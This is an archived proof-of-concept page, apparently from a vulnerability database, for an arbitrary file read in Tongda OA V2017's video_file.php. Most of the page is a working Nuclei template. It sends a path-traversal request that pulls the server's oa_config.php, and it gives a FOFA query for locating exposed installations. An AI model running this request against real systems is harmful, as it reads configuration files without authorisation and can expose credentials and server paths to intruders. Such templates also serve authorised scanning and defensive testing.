---
title: 'tongda-video-file-read: Tongda OA V2017 Video File - Arbitrary File Read'
cve: ''
severity: 中危
type: ''
vendor: tongda2000
product: Tongda OA V2017
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/tongda/tongda-video-file-read.yaml
biupoc_url: https://poc.biu.life/ti/FT_GVFlg7h6jRahmTFohyPq-fhMaI3bjOMk7eLrcZ5gtrOakDHEPzdTpV5vpBoT2jtBui7C1Gj1aRRhvwU3StVyaePlOblfQNwfEusUM_X4YLC2G
references:
- https://github.com/myh0st/scripts/blob/master/tongda-v2017-video-file-file-read.py
- https://peiqi.wgpsec.org/wiki/oa/%E9%80%9A%E8%BE%BEOA/%E9%80%9A%E8%BE%BEOA%20v2017%20video_file.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.html
- https://cn-sec.com/archives/1467872.html
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/tongda/tongda-video-file-read.yaml
- https://blog.csdn.net/qq_33608000/article/details/127157183
---

# tongda-video-file-read: Tongda OA V2017 Video File - Arbitrary File Read

> 数据来源：[BiuPoC](https://poc.biu.life/ti/FT_GVFlg7h6jRahmTFohyPq-fhMaI3bjOMk7eLrcZ5gtrOakDHEPzdTpV5vpBoT2jtBui7C1Gj1aRRhvwU3StVyaePlOblfQNwfEusUM_X4YLC2G) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Tongda OA V2017
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

There is an arbitrary file reading vulnerability in Extreme OA video_file.php. An attacker can obtain sensitive files on the server through the vulnerability.

## PoC

```yaml
id: tongda-video-file-read

info:
  name: Tongda OA V2017 Video File - Arbitrary File Read
  author: SleepingBag945
  severity: medium
  description: |
    There is an arbitrary file reading vulnerability in Extreme OA video_file.php. An attacker can obtain sensitive files on the server through the vulnerability.
  reference:
    - http://wiki.peiqi.tech/wiki/oa/%E9%80%9A%E8%BE%BEOA/%E9%80%9A%E8%BE%BEOA%20v2017%20video_file.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.html
  classification:
    cpe: cpe:2.3:a:tongda2000:office_anywhere_2017:*:*:*:*:*:*:*:*
    cwe-id: CWE-23,CWE-73
  metadata:
    verified: true
    max-request: 1
    fofa-query: icon_hash="1967132225"
    product: office_anywhere_2017
    vendor: tongda2000
  tags: tongda,lfi,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/general/mytable/intel_view/video_file.php?MEDIA_DIR=../../../inc/&MEDIA_NAME=oa_config.php"

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "$ROOT_PATH"
          - "$ATTACH_PATH"

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100a7c2b206cb8cbe165232f142d08d57f755ac8c3f18d26bd769238b84dd3f1c22022100e57b6a221a2fb558baa6076cf389457d1dabeda04da43d43c543756294d9da17:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_tongda-video-file-read-tongda-oa-v2017-video-file-arbitrary-file-read.yaml`](../../pocs/2025/2025_tongda-video-file-read-tongda-oa-v2017-video-file-arbitrary-file-read.yaml)


## 参考链接

- https://github.com/myh0st/scripts/blob/master/tongda-v2017-video-file-file-read.py
- https://peiqi.wgpsec.org/wiki/oa/%E9%80%9A%E8%BE%BEOA/%E9%80%9A%E8%BE%BEOA%20v2017%20video_file.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.html
- https://cn-sec.com/archives/1467872.html
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/tongda/tongda-video-file-read.yaml
- https://blog.csdn.net/qq_33608000/article/details/127157183
